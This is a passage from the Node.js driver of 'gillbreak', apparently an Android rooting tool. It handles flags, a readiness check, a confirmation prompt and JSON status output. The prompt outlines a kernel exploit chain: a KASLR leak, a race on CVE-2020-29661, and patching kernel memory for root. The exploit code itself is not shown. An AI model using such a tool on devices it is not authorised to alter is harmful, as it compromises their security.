    printBanner();
    console.log(HELP);
    return 0;
  }
  if (opts.version) {
    if (jsonMode) {
      state.ok = true;
      state.status = 'version';
      state.exitCode = 0;
      return 0;
    }
    console.log(`gillbreak ${VERSION}`);
    return 0;
  }
  if (opts.upgradeHelp) {
    if (jsonMode) {
      state.ok = true;
      state.status = 'upgrade_help';
      state.exitCode = 0;
      state.upgradeGuide = UPGRADE_GUIDE;
      return 0;
    }
    printBanner();
    printUpgradeGuide();
    return 0;
  }

  printBanner();
  if (opts.yes && !jsonMode && !quietMode) {
    console.log(cy('  AUTOPILOT: -y accepted; prompt suppressed after readiness passes.'));
  }

  const check = await readinessCheck();
  if (!check.ok) return check.code;

  if (opts.check) {
    section('READINESS CHECK COMPLETE');
    step('OK', 'check', 'no device changes were made');
    state.ok = true;
    state.status = check.alreadyRooted ? 'already_rooted' : 'ready';
    state.exitCode = 0;
    return 0;
  }

  if (check.alreadyRooted) {
    return verifyAndFinish(check.serial, true);
  }

  if (jsonMode && !opts.yes) {
    step('FAIL', 'confirmation', 'JSON mode requires -y/--yes to perform the root');
    state.status = 'confirmation_required';
    state.error = '--json requires -y/--yes';
    return 1;
  }

  if (!opts.yes && !jsonMode) {
    blank();
    box([
      'GILLBREAK will now:',
      '  1. Upload three small binaries to /data/local/tmp.',
      '  2. Leak the current KASLR slide.',
      '  3. Race CVE-2020-29661 until the heap placement lands.',
      '  4. Patch kernel memory for temporary root (until reboot).',
      '',
      'Do not unplug USB. Keep the screen awake if possible.',
      'A missed race attempt is normal and is retried automatically.',
    ], cy);
    const answer = await ask('\n' + cy('ARM GILLBREAK? [y/N] '));
    if (!/^y(es)?$/i.test(answer.trim())) {
      console.log('Aborted; no changes made.');
      state.ok = true;
      state.status = 'aborted';
      state.exitCode = 0;
      return 0;
    }
  }

  return await runExploit(check.serial);
}

main()
  .then((code) => {
    process.exitCode = code;
    if (jsonMode) {
      state.exitCode = code;
      state.ok = code === 0;
      if (!state.ok && !state.status) state.status = 'failed';
      console.log(JSON.stringify(state, null, 2));
    }
  })
  .catch((err) => {
    if (jsonMode) {
      state.exitCode = 1;
      state.ok = false;
      state.status = 'error';
      state.error = err && err.message ? err.message : String(err);
      console.log(JSON.stringify(state, null, 2));
    } else {
      console.error(r(`\n[FATAL] ${err && err.message ? err.message : err}`));
    }
    process.exitCode = 1;
  });
